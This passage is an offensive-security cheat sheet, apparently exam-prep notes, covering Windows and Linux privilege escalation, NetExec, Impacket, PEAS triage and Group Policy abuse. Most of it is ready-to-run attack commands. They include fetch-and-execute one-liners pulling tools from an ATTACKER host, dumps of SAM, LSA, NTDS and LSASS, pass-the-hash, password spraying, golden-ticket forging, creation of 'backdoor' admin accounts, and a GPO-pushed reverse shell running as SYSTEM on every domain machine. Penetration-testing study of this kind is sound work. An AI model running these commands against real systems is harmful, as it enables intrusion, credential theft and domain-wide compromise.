powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML"

# Everything + all formats
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Audit -Report PrivescCheck_$($env:COMPUTERNAME) -Format TXT,HTML,CSV,XML"
```

#### 7.17.2.2 Parameters

| Flag | Description |
|------|---------|
| `-Extended` | Additional checks (exploit dev, post-exploitation) |
| `-Audit` | audit checks (config issues) |
| `-Experimental` | Test checks |
| `-Report <PREFIX>` | Save report with specified prefix |
| `-Format <FORMAT>` | TXT, HTML, CSV, XML |
| `-Risky` | Checks that trigger AV/EDR |
| `-Silent` | No terminal output (for scheduled task) |
| `-Force` | Run even with admin privileges |

#### 7.17.2.3 ⚡ Quick Triage — High Severity only

```powershell
# Run + Save
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report privesc -Format TXT"

# Just search for High Severity (in Kali):
grep -i "Severity: High\|Vulnerable - Severity: High" privesc.txt

# Or in PowerShell:
Select-String -Path "privesc.txt" -Pattern "Severity: High"

# Privilege Escalation category only:
grep -i "TA0004 - Privilege Escalation" privesc.txt -A 20
```

#### 7.17.2.4 🎨 HTML Report — the best way to analyze

```powershell
# Generate HTML report
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report report -Format HTML"

# Transfer to Kali and open in browser
# Columns: Category | DisplayName | Description | Severity | ResultRawString
# Sort by Severity column → High first!
```

---

### 7.17.3 ⚡ 2. PowerUp.ps1 — by HarmJ0y

The most classic PowerShell tool PrivEsc. Its output shows `[*] Vulnerable`.

#### 7.17.3.1 Basic Execution (continued)

```powershell
# Load from disk
powershell -ep bypass
. .\PowerUp.ps1

# Run all checks
Invoke-AllChecks

# Save output
Invoke-AllChecks | Out-File -Encoding ASCII checks.txt

# One-liner (no disk)
powershell -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER/PowerUp.ps1'); Invoke-AllChecks"
```

#### 7.17.3.2 Individual Checks — only the important ones

```powershell
# Services — the most important part
Get-ServiceUnquoted -Verbose                    # Unquoted Service Paths
Get-ModifiableServiceFile -Verbose              # Writable service binaries
Get-ModifiableService -Verbose                  # Modifiable service config
Invoke-ServiceAbuse -Name "VulnService"         # Service exploit

# Registry
Get-RegistryAlwaysInstallElevated               # MSI always install as SYSTEM
Get-RegistryAutologon                           # Autologon credentials
Get-ModifiableRegistryAutoRun                   # Writable autorun keys

# Files & Creds
Get-UnattendedInstallFile                       # Unattend.xml files
Get-Webconfig                                   # Web.config credentials
Get-ProcessTokenPrivilege                       # Current token privileges
Get-ProcessTokenGroup                           # Token groups

# GPP Passwords
Get-CachedGPPPassword                           # Group Policy Preferences
```

#### 7.17.3.3 ⚡ Quick Triage — Vulnerable only

```powershell
# Run + filter
Invoke-AllChecks | Tee-Object -FilePath powerup.txt

# In Kali:
grep -i "\[\*\] Vulnerable\|\[+\]\|AbuseFunction" powerup.txt

# Or in PowerShell:
Select-String -Path "powerup.txt" -Pattern "\[\*\] Vulnerable"
```

#### 7.17.3.4 Auto-Exploitation (Caution!)

```powershell
# Add user to Administrators via service abuse
Invoke-ServiceAbuse -Name "VulnService" -UserName "backdoor" -Password "Pass123!"

# Custom command
Invoke-ServiceAbuse -Name "VulnService" -Command "net localgroup Administrators domain\user /add"

# Write malicious service binary
Write-ServiceBinary -Name "VulnService" -UserName "backdoor" -Password "Pass123!"
Install-ServiceBinary -Name "VulnService"  # Backup + Replace
Restore-ServiceBinary -Name "VulnService"  # Restore original
```

---

### 7.17.4 3. Seatbelt.exe — by GhostPack

C# enumeration tool. The output is very detailed but not structured. You can filter with `-group`.

#### 7.17.4.1 Basic Execution (continued)

```cmd
# Help
Seatbelt.exe

# Run ALL checks
Seatbelt.exe -group=all

# Quiet mode + JSON output (best for parse)
Seatbelt.exe -group=all -q -outputfile="C:\Temp\all.json"

# Full output (no filtering)
Seatbelt.exe -group=all -full
```

#### 7.17.4.2 Command Groups

| Group | Order | Application |
|-------|-------|--------|
| **system** | `Seatbelt.exe -group=system` | OS, services, patches, AV |
| **user** | `Seatbelt.exe -group=user` | Current user (or ALL if elevated) |
| **remote** | `Seatbelt.exe -group=remote` | Remote-focused checks |
| **misc** | `Seatbelt.exe -group=misc` | Miscellaneous |
| **chromium** | `Seatbelt.exe -group=chromium` | Chrome/Edge/Brave data |
| **slack** | `Seatbelt.exe -group=slack` | Slack workspace data |
| **all** | `Seatbelt.exe -group=all` | EVERYTHING |

#### 7.17.4.3 OSCP-Focused Commands

```cmd
# PrivEsc Enumeration (fast and targeted)
Seatbelt.exe TokenPrivileges TokenGroups UAC LAPS Services ScheduledTasks

# Credential Hunting
Seatbelt.exe CredEnum DpapiMasterKeys WindowsVault PowerShellHistory WindowsAutoLogon RegistryAutoLogons

# Service Misconfigurations
Seatbelt.exe Services ScheduledTasks UAC

# Network & Lateral Movement
Seatbelt.exe NetworkShares MappedDrives RDPSessions LogonSessions TcpConnections

# Defensive Products (for evasion)
Seatbelt.exe AntiVirus WindowsDefender Sysmon AMSIProviders AppLocker

# Browser Data
Seatbelt.exe -group=chromium
Seatbelt.exe FirefoxHistory FirefoxPresence
```

#### 7.17.4.4 ⚡ Quick Triage — Just Interesting

```cmd
# Save output
Seatbelt.exe -group=all -q > seatbelt.txt

# In Kali, only the important ones:
grep -iE "(TokenPrivileges|InterestingProcesses|InterestingFiles|CredEnum|WindowsAutoLogon|Unquoted|Modifiable)" seatbelt.txt

# or JSON parse:
cat all.json | python3 -m json.tool | grep -i "vulnerable\|interesting\|credential"
```

#### 7.17.4.5 Remote Execution

```cmd
# Remote system enumeration
Seatbelt.exe -group=remote -computername=TARGET -username=DOMAIN\user -password="PASS"

# Remote with specific checks
Seatbelt.exe OSInfo LocalUsers -computername=TARGET -username=DOMAIN\admin -password="PASS"
```

---



#### 7.17.4.6 Step 1: Run All Tools + Save

```powershell
# PowerShell one-liner to run all tools + save
powershell -ep bypass -c "
. .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report privesc -Format TXT,HTML;
. .\PowerUp.ps1; Invoke-AllChecks | Out-File powerup.txt -Encoding ASCII;
.\Seatbelt.exe -group=all -q -outputfile=seatbelt.json
"
```

#### 7.17.4.7 Step 2: Transfer to Kali

```bash
# From Kali
impacket-smbclient user:pass@TARGET -c 'use C$; get \\Windows\\Temp\\privesc.txt'
impacket-smbclient user:pass@TARGET -c 'use C$; get \\Windows\\Temp\\powerup.txt'
impacket-smbclient user:pass@TARGET -c 'use C$; get \\Windows\\Temp\\seatbelt.json'
```

#### 7.17.4.8 Step 3: Automated Analysis Script

```bash
#!/bin/bash
# save as: analyze_privesc.sh
# chmod +x analyze_privesc.sh

echo "========== PRIVESCHECK HIGH SEVERITY =========="
grep -i "Severity: High" privesc.txt -B 2 -A 10

echo ""
echo "========== POWERUP VULNERABLE =========="
grep -i "\[\*\] Vulnerable\|AbuseFunction" powerup.txt

echo ""
echo "========== SEATBELT TOKENS =========="
python3 -c "
import json
with open('seatbelt.json') as f:
    data = json.load(f)
    for item in data:
        if 'TokenPrivileges' in str(item) or 'Interesting' in str(item):
            print(json.dumps(item, indent=2))
"
```

#### 7.17.4.9 Step 4: Priority Matrix (mentally or in notes)

| Priority | Source | Indicator | Action |
|----------|--------|-----------|--------|
| **P0** | PrivescCheck | `Severity: High` + `Vulnerable` | Immediate exploit |
| **P0** | PowerUp | `[*] Vulnerable` + `AbuseFunction` | Auto-exploit |
| **P0** | Seatbelt | `SeImpersonatePrivilege` | GodPotato/JuicyPotato |
| **P1** | PrivescCheck | `Severity: Medium` | Manual check |
| **P1** | PowerUp | `[!] Potentially Vulnerable` | Verify manually |
| **P1** | Seatbelt | `Unquoted Service Path` | Binary hijacking |
| **P2** | Any | Credentials in files/history | Try reuse |
| **P3** | Any | Kernel version / missing patches | Check exploit-db |

---

### 7.17.5 5. Exam day workflow

```powershell
# 1. Upload tools
certutil -urlcache -split -f http://ATTACKER:8000/PrivescCheck.ps1 C:\Windows\Temp\PrivescCheck.ps1
certutil -urlcache -split -f http://ATTACKER:8000/PowerUp.ps1 C:\Windows\Temp\PowerUp.ps1
certutil -urlcache -split -f http://ATTACKER:8000/Seatbelt.exe C:\Windows\Temp\Seatbelt.exe

# 2. Run PrivescCheck (the fastest and most structured)
cd C:\Windows\Temp
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report privesc -Format TXT,HTML"

# 3. Run PowerUp (for auto-exploitation)
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks | Out-File powerup.txt -Encoding ASCII"

# 4. Run Seatbelt (for additional information)
.\Seatbelt.exe -group=all -q -outputfile=seatbelt.json

# 5. Download results to Kali
# 6. Run analyze_privesc.sh
# 7. Focus on P0 items first!
```

---

### 7.17.6 Pro Tips

1. **Run PrivescCheck first** — it has structured output and severity ranking
2. **Second PowerUp** — If it finds `[*] Vulnerable`, copy-paste `AbuseFunction`
3. **Seatbelt on the third** — for additional information and credential hunting
4. **Always put `-Report` or `Tee-Object`** — Outputs are critical
5. **Open the PrivescCheck HTML report in the browser** — it has sort and filter
6. **SeImpersonatePrivilege = instant SYSTEM** — GodPotato or JuicyPotato
7. **AlwaysInstallElevated = MSI payload** — `msfvenom -p windows/x64/shell_reverse_tcp -f msi`

---


## 7.18 NetExec (NXC) + Impacket + PEAS Cheat Sheet

### 7.18.1 1. NetExec (NXC) — The New CME

NetExec is a modern alternative to CrackMapExec. General Syntax:

```bash
nxc <protocol> <target> [auth] [options] [-M module]
```

#### 7.18.1.1 Supported Protocols
`smb` | `ldap` | `winrm` | `mssql` | `ssh` | `ftp` | `rdp` | `vnc` | `wmi`

---

#### 7.18.1.2 Authentication Methods

```bash
# Null Session (Anonymous)
nxc smb 10.10.10.10 -u '' -p '' --shares
nxc smb 10.10.10.10 -u a -p '' --shares

# Guest
nxc smb 10.10.10.10 -u guest -p '' --shares

# Local Auth
nxc smb 10.10.10.10 -u admin -p 'Password123!'
nxc smb 10.10.10.10 -u admin -H 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0'

# Pass-the-Hash (NTLM)
nxc smb 10.10.10.10 -u admin -H 'NTLM_HASH'
nxc winrm 10.10.10.10 -u admin -H 'NTLM_HASH'
nxc rdp 10.10.10.10 -u admin -H 'NTLM_HASH'

# Pass-the-Ticket (Kerberos)
nxc smb 10.10.10.10 -k -u admin
nxc winrm 10.10.10.10 -k -u admin --use-kcache

# Kerberos Auth with password
nxc smb dc01.domain.local -u admin -p 'Pass123!' -k --use-kcache
```

---

#### 7.18.1.3 Enumeration — SMB

```bash
# Basic info + signing
nxc smb 10.10.10.10

# List shares
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --shares

# List shares with null
nxc smb 10.10.10.10 -u '' -p '' --shares

# RID Brute-Force (enumerate users)
nxc smb 10.10.10.10 -u '' -p '' --rid-brute

# Spider shares (find files)
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M spider_plus

# Download file
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --get-file 'share\\path\\file.txt' local.txt

# Upload file
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --put-file local.exe 'share\\path\\file.exe'

# Generate hosts file
nxc smb 10.10.10.10 --generate-hosts-file hosts.txt

# Check SMB signing (for relay attacks)
nxc smb 10.10.10.0/24 --gen-relay-list relay.txt
```

---

#### 7.18.1.4 Enumeration — LDAP

```bash
# Basic LDAP enum
nxc ldap 10.10.10.10 -u admin -p 'Pass123!'

# List all users
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' --users

# List all groups
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' --groups

# Get user descriptions (might have passwords!)
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M get-desc-users

# AS-REP Roasting
nxc ldap 10.10.10.10 -u '' -p '' --asreproast asrep.txt
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' --asreproast asrep.txt

# Kerberoasting
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' --kerberoasting kerb.txt

# BloodHound collection
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M bloodhound --dns-server 10.10.10.10

# LAPS passwords
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M laps

# MachineAccountQuota
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M maq

# ADCS Enumeration
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M adcs

# Delegation misconfigurations
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M get-network
```

---

#### 7.18.1.5 Enumeration — WinRM / MSSQL / SSH / FTP

```bash
# WinRM access check
nxc winrm 10.10.10.10 -u admin -p 'Pass123!'

# Execute command via WinRM
nxc winrm 10.10.10.10 -u admin -p 'Pass123!' -x 'whoami'
nxc winrm 10.10.10.10 -u admin -p 'Pass123!' -X 'Get-LocalGroupMember Administrators'

# MSSQL access + priv esc
nxc mssql 10.10.10.10 -u sa -p 'Pass123!' -M mssql_priv

# Execute via MSSQL (xp_cmdshell)
nxc mssql 10.10.10.10 -u sa -p 'Pass123!' -x 'whoami'

# SSH check
nxc ssh 10.10.10.10 -u admin -p 'Pass123!'

# FTP check
nxc ftp 10.10.10.10 -u anonymous -p anonymous
nxc ftp 10.10.10.10 -u admin -p 'Pass123!' --ls
```

---

#### 7.18.1.6 💀 Credential Dumping

```bash
# SAM dump
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --sam

# LSA dump (needs admin)
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --lsa

# NTDS.dit dump (DC only)
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --ntds drsuapi
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --ntds vss

# DPAPI secrets
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --dpapi

# LSASS dump
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M lsassy

# gMSA passwords
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M gmsa

# Group Policy Preferences (cPassword)
nxc smb 10.10.10.10 -u '' -p '' -M gpp_password
```

---

#### 7.18.1.7 🔄 Password Spraying & Brute-Force

```bash
# Password spray SMB
nxc smb 10.10.10.0/24 -u users.txt -p 'Password123!' --continue-on-success

# Spray across all protocols
nxc smb 10.10.10.0/24 -u users.txt -p passwords.txt --continue-on-success
nxc winrm 10.10.10.0/24 -u users.txt -p passwords.txt --continue-on-success

# Spray with delay (avoid lockout)
nxc smb 10.10.10.0/24 -u users.txt -p passwords.txt --continue-on-success --jitter 5

# Combo list (user:pass)
nxc smb 10.10.10.0/24 -C creds.txt --no-bruteforce --continue-on-success
```

---

#### 7.18.1.8 🎭 Post-Exploitation Modules

```bash
# Enable RDP
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M rdp -o ACTION=enable

# Check AlwaysInstallElevated
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M install_elevated

# Enumerate AV/EDR
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M enum_avproducts

# Token impersonation
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M impersonate

# Firefox creds dump
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M firefox

# KeePass discovery
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M keypass_discover

# Registry query
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M reg-query -o KEY=HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run

# Add computer to domain
nxc ldap 10.10.10.10 -u admin -p 'Pass123!' -M add-computer -o NAME=EVILPC$

# Coerce auth (PetitPotam/PrintSpooler)
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -M coerce_plus
```

---

#### 7.18.1.9 Command Execution

```bash
# SMB exec (default: wmiexec)
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -x 'whoami'

# SMB exec with specific method
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --exec-method mmcexec -x 'whoami'
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --exec-method atexec -x 'whoami'
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --exec-method smbexec -x 'whoami'
nxc smb 10.10.10.10 -u admin -p 'Pass123!' --exec-method wmiexec -x 'whoami'

# PowerShell execution
nxc smb 10.10.10.10 -u admin -p 'Pass123!' -X 'Get-Process'

# WinRM command
nxc winrm 10.10.10.10 -u admin -p 'Pass123!' -x 'whoami'
```

---

### 7.18.2 2. Impacket Cheat Sheet

Impacket is a collection of Python tools for network protocols. It can be run in Kali with prefix `impacket-`.

---

#### 7.18.2.1 🗂️ Core Tools

| Tools           | Application                            | Order                                                                                                 |
| --------------- | --------------------------------- | ----------------------------------------------------------------------------------------------------- |
| **secretsdump** | Dump SAM/NTDS/LSA                 | `impacket-secretsdump domain/admin:pass@10.10.10.10`                                                  |
| **psexec**      | Remote SYSTEM shell               | `impacket-psexec admin:pass@10.10.10.10`                                                              |
| **smbexec**     | Remote shell (stealthier)         | `impacket-smbexec admin:pass@10.10.10.10`                                                             |
| **wmiexec**     | Remote shell via WMI              | `impacket-wmiexec admin:pass@10.10.10.10`                                                             |
| **atexec**      | Remote command via Task Scheduler | `impacket-atexec admin:pass@10.10.10.10 "whoami"`                                                     |
| **smbclient**   | SMB client interactive            | `impacket-smbclient admin:pass@10.10.10.10`                                                           |
| **mssqlclient** | MSSQL interactive                 | `impacket-mssqlclient sa:pass@10.10.10.10`                                                            |
| **GetUserSPNs** | Kerberoasting                     | `impacket-GetUserSPNs domain/admin:pass@DC_IP -request`                                               |
| **GetNPUsers**  | AS-REP Roasting                   | `impacket-GetNPUsers domain/ -no-pass -usersfile users.txt -dc-ip DC_IP`                              |
| **lookupsid**   | SID enumeration                   | `impacket-lookupsid guest@10.10.10.10`                                                                |
| **rpcdump**     | RPC endpoints                     | `impacket-rpcdump 10.10.10.10`                                                                        |
| **ticketer**    | Forge Golden/Silver tickets       | `impacket-ticketer -nthash HASH -domain-sid SID -spn SPN user`                                        |
| **raiseChild**  | Child-to-Parent domain escalation | `impacket-raiseChild domain/user:pass`                                                                |
| **chowner**     | Change object owner in AD         | `impacket-owneredit -action write -owner admin -target target domain/admin:pass@DC`                   |
| **dacledit**    | Edit DACL                         | `impacket-dacledit -action write -rights DCSync -principal admin -target domain domain/admin:pass@DC` |

---

#### 7.18.2.2 💀 secretsdump — The King

```bash
# Local SAM + SECURITY (from files)
impacket-secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL

# Remote SAM (admin required)
impacket-secretsdump admin:pass@10.10.10.10

# Remote NTDS.dit (DC only, DCSync)
impacket-secretsdump domain/admin:pass@DC_IP -just-dc
impacket-secretsdump domain/admin:pass@DC_IP -just-dc-ntlm
impacket-secretsdump domain/admin:pass@DC_IP -just-dc-user krbtgt

# Pass-the-Hash
impacket-secretsdump -hashes 'LM:NTLM' admin@10.10.10.10

# Dump only hashes (no history)
impacket-secretsdump admin:pass@10.10.10.10 -history
```

---

#### 7.18.2.3 Remote Shells

```bash
# PsExec — SYSTEM shell
impacket-psexec admin:pass@10.10.10.10
impacket-psexec -hashes 'LM:NTLM' admin@10.10.10.10

# SMBExec — stealthier, no service install
impacket-smbexec admin:pass@10.10.10.10

# WMIExec — even stealthier
impacket-wmiexec admin:pass@10.10.10.10
impacket-wmiexec -hashes 'LM:NTLM' admin@10.10.10.10

# AtExec — for one-off commands
impacket-atexec admin:pass@10.10.10.10 "whoami"
impacket-atexec admin:pass@10.10.10.10 "net user hacker Pass123! /add"
```

---

#### 7.18.2.4 🍖 Kerberoasting & AS-REP

```bash
# Kerberoasting
impacket-GetUserSPNs domain.local/admin:pass@DC_IP -request -outputfile kerb.txt
impacket-GetUserSPNs domain.local/admin:pass@DC_IP -request -dc-ip DC_IP -outputfile kerb.txt

# AS-REP Roasting
impacket-GetNPUsers domain.local/ -no-pass -usersfile users.txt -dc-ip DC_IP -outputfile asrep.txt
impacket-GetNPUsers domain.local/ -k -no-pass -usersfile users.txt -dc-ip DC_IP

# Crack with hashcat
hashcat -m 13100 kerb.txt rockyou.txt --force
hashcat -m 18200 asrep.txt rockyou.txt --force
```

---

#### 7.18.2.5 📁 SMB Client

```bash
# Interactive SMB shell
impacket-smbclient admin:pass@10.10.10.10

# List shares
impacket-smbclient admin:pass@10.10.10.10 -c 'shares'

# Download file
impacket-smbclient admin:pass@10.10.10.10 -c 'use share; get file.txt'

# Upload file
impacket-smbclient admin:pass@10.10.10.10 -c 'use share; put file.exe'

# Pass-the-Hash
impacket-smbclient -hashes 'LM:NTLM' admin@10.10.10.10
```

---

#### 7.18.2.6 🎫 Ticketer (Golden/Silver Tickets)

```bash
# Golden Ticket
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain domain.local administrator

# Silver Ticket (for CIFS)
impacket-ticketer -nthash SERVICE_HASH -domain-sid S-1-5-21-... -domain domain.local -spn cifs/target.domain.local administrator

# Export to ccache
export KRB5CCNAME=administrator.ccache

# Use with smbclient
impacket-smbclient -k -no-pass target.domain.local
```

---

### 7.18.3 3. WinPEAS / LinPEAS — Fast Triage Guide

PEAS has **a lot** of output. The key to success: **Only read the colors, not everything.**

---

#### 7.18.3.1 🎨 Color Codes (Priority System)

| Color | Meaning | Action |
|-----|------|-------|
| 🔴 **Red on Yellow** | **95%+ PrivEsc** | **read and exploit immediately** |
| 🔴 **Red** | Worth investigating | Probably exploitable, check |
| 🟡 **Yellow** | Should know about this | May be useful, but lower priority |
| 🟢 **Green/Cyan** | Informational | Just info, first time ignore |
| 🔵 **Light Blue** | Usernames/Active users | for lateral movement |

---

#### 7.18.3.2 ⚡ LinPEAS — Quick Wins (just look this up)

```bash
# Run with color output save
./linpeas.sh | tee linpeas_output.txt

# or fast execution (high priority only)
./linpeas.sh -q | tee linpeas.txt
```

##### 7.18.3.2.1 Red-on-Yellow — instant grep
```bash
# Only high-confidence findings
grep -aE $'\033\\[1;31;103m' linpeas_output.txt

# or with less and color search (if the terminal supports ANSI)
less -R linpeas_output.txt
# then Ctrl+F for "95%"
```

##### 7.18.3.2.2 Key Sections for practical test

| Section | What neck | Quick order |
|---------|---------|-----------|
| **SUID/SGID** | SUID binaries with GTFOBins | `grep -i "suid" linpeas.txt` |
| **Sudo** | NOPASSWD, writable sudoers | `grep -i "sudo" linpeas.txt` |
| **Cron** | Writable cron scripts, PATH hijack | `grep -i "cron" linpeas.txt` |
| **Capabilities** | cap_setuid, cap_sys_admin | `grep -i "capab" linpeas.txt` |
| **Writable files** | /etc/passwd, /etc/shadow, scripts | `grep -i "writable" linpeas.txt` |
| **Kernel** | CVEs with public exploits | `grep -i "kernel" linpeas.txt` |
| **Passwords** | Hardcoded creds in files | `grep -i "password" linpeas.txt` |
| **Containers** | Docker socket, LXD, Kubernetes | `grep -i "docker\|container" linpeas.txt` |
| **Network** | Listeners, localhost services | `grep -i "127.0.0.1\|localhost" linpeas.txt` |

---

#### 7.18.3.3 ⚡ WinPEAS — Quick Wins

```bash
# Run and save
.\winPEASx64.exe > winpeas.txt

# Or just system info + services (faster)
.\winPEASx64.exe systeminfo servicesinfo > winpeas.txt
```

##### 7.18.3.3.1 Key Sections for the practical test (continued)

| Section | What neck | Grep |
|---------|---------|------|
| **Services** | Unquoted paths, weak permissions, modifiable | `(Unquoted Service Path)\|(Permissions)` |
| **Registry** | AlwaysInstallElevated, Autoruns | `AlwaysInstallElevated` |
| **Credentials** | Saved creds, SAM, DPAPI, browser | `(Credential)\|(Password)` |
| **Tokens** | SeImpersonate, SeAssignPrimaryToken | `SeImpersonatePrivilege` |
| **AV/EDR** | Defender status, exclusions | `(Windows Defender)\|(Exclusion)` |
| **Scheduled Tasks** | Writable tasks | `(Scheduled Task)` |
| **Applications** | Vulnerable apps, old versions | `(Vulnerable)` |

---

### 7.18.4 4. The PEAS Analysis Strategy (your main solution)

PEAS output has about 3000-5000 lines. Follow this workflow:

#### 7.18.4.1 Step 1: Whirlpool (Automated Triage) ⭐⭐⭐

Whirlpool is a Python tool that parses the output of LinPEAS/WinPEAS and generates a ranked exploitation playbook.

```bash
# Installation
pipx install git+https://github.com/Real-Fruit-Snacks/Whirlpool.git

# LinPEAS analysis
whirlpool linpeas_output.txt --profile oscp

# Only quick wins
whirlpool linpeas_output.txt --quick-wins

# Markdown output
whirlpool linpeas_output.txt --format markdown --output report.md
```

**Advantages:**
- 329 GTFOBins and 86 internal LOLBAS
- 42 kernel exploits with compatibility matrix
- Attack chain detection (cron PATH + writable script)
- Works offline (no API)

---

#### 7.18.4.2 Step 2: Manual Grep Pipeline (if not Whirlpool)

```bash
# LinPEAS — red-on-yellow + keywords only
cat linpeas.txt | grep -aE $'\033\\[1;31;103m' > critical.txt
cat linpeas.txt | grep -iE "(suid|sudo|cron|writable|capab|kernel|docker|password)" > interesting.txt

# WinPEAS — high value only
cat winpeas.txt | grep -iE "(AlwaysInstallElevated|Unquoted|SeImpersonate|SeAssignPrimary|Modifiable|Writable|Password|Credential|Vulnerable)" > critical.txt
```

---

#### 7.18.4.3 Step 3: Priority Matrix (mental)

| Priority | What to look for | Probability of success |
|--------|---------|---------------|
| **P0** | SUID binary with GTFOBins | 95% |
| **P0** | NOPASSWD sudo | 95% |
| **P0** | Writable /etc/passwd or /etc/sudoers | 95% |
| **P1** | Cron writable scripts | 80% |
| **P1** | Docker socket or LXD | 80% |
| **P1** | Kernel CVE public exploit | 70% |
| **P2** | Capabilities (cap_setuid) | 70% |
| **P2** | PATH hijacking | 60% |
| **P3** | Network localhost services | 50% |
| **P3** | Passwords in history/files | 40% |

---

#### 7.18.4.4 Windows Priority Matrix

| Priority | What to look for | Exploit |
|--------|---------|----------|
| **P0** | SeImpersonatePrivilege | JuicyPotato / RoguePotato / PrintSpooler |
| **P0** | AlwaysInstallElevated | MSI payload with msiexec |
| **P0** | Unquoted Service Path | Service binary hijacking |
| **P1** | Modifiable service | Change service binary |
| **P1** | Saved credentials | `cmdkey /list` + `runas` |
| **P1** | Weak registry permissions | Registry run key hijack |
| **P2** | Autorun writable | Place payload in startup |
| **P2** | Vulnerable drivers | Driver exploitation |

---



#### 7.18.4.5 Linux Box
```bash
# 1. Upload LinPEAS
wget http://ATTACKER:8000/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh

# 2. Run
./linpeas.sh | tee /tmp/lin.txt

# 3. Transfer to Kali and analyze
# On Kali:
whirlpool lin.txt --profile oscp --quick-wins

# or quick grep:
grep -i "suid\|sudo\|cron\|writable\|capab\|kernel" lin.txt | less
```

#### 7.18.4.6 Windows Box
```bash
# 1. Upload WinPEAS
certutil -urlcache -split -f http://ATTACKER:8000/winPEASx64.exe C:\Windows\Temp\winpeas.exe

# 2. Run
C:\Windows\Temp\winpeas.exe > C:\Windows\Temp\win.txt

# 3. Download back
impacket-smbclient attacker:pass@TARGET -c 'use C$; get \\Windows\\Temp\\win.txt'

# 4. Analyze
whirlpool win.txt --profile oscp --quick-wins
```

---

### 7.18.5 Pro Tips (continued)

1. **LinPEAS `-q` mode** — only shows high priority (faster)
2. **WinPEAS `quiet`** — stealth mode, less noise
3. **Always save the output** — `| tee` or `>` is vital
4. **Less + `/` for search** — search in less with `/`, not with eyes
5. **GTFOBins/LOLBAS** — Check any suspicious SUIDs or binaries there immediately
6. **Kernel exploits should be the last resort** — Check misconfigurations first
7. **Test Whirlpool Before You Take It** — Practice on practice environments

---

## 7.19 GPO

**Enumeration**
Checking the existence of the directory module
```powershell
Get-Module -ListAvailable ActiveDirectory
```
Simple check of GPO access
```powershell
Get-GPO -All | Get-GPPermission -TargetName "charlotte" -TargetType User
```



/usr/share/windows-resources/powersploit/Recon/PowerView.ps1
```powershell
.\PowerView.ps1
```
Capture write accesses with PowerView
```powershell
Get-DomainObjectAcl -Identity "charlotte" | ? {($_.ActiveDirectoryRights -like "*Write*") -and ($_.ObjectType -eq "f30e3bc2-273c-11d2-8135-00c04fb177f1")}
```
Advanced loop script to find access without error
```powershell
Get-GPO -All | % { $g = $_; try { $p = $g | Get-GPPermission -TargetName "charlotte" -TargetType User -ErrorAction Stop; if ($p) { Write-Host "Found: $($g.DisplayName) - ID: $($g.Id) - Perm: $($p.Permission)" } } catch {} }
```
Charlotte has **Full Control** (GpoEditDeleteModifySecurity) access on **Default Domain Policy**.

**GPO Immediate Task Abuse**
Automated abuse with the SharpGPOAbuse tool
Administer another user
```powershell
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount eric.wallows --GPOName "Default Domain Policy"
```
Charlotte's forced self-admin
```powershell
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy" --force
```

> [!hint]
> Immediate Task
> Add to the admin group by running the command line
> ```powershell
> .\SharpGPOAbuse.exe --RunCommand --Command "net localgroup administrators charlotte /add" --GPOName "Default Domain Policy"
> ```
> As soon as the policy is updated on the domain computers, Windows will automatically add your user to the local **Administrators** group of those systems.
>

Reverse shell implementation is hidden and coded
```powershell
.\SharpGPOAbuse.exe --RunCommand --Command "powershell.exe -e <BASE64_REVERSE_SHELL>" --GPOName "Default Domain Policy"
```
All systems under this policy will immediately execute that powershell command with **SYSTEM** access.


Grant full access to another user with a native Windows command
```powershell
Set-GPPermission -Name "Default Domain Policy" -TargetName "eric.wallows" -TargetType User -PermissionLevel GpoEditDeleteModifySecurity
```

> [!hint]
>
> #### Step 1: Find the XML file path
>
> Manual XML Manipulation Method (Scheduled Tasks)
>
> First, you need to go to the settings folder related to Tasks in the desired GPO. The path is usually here:
> `User` or `Computer` > `Preferences` > `ScheduledTasks`
>
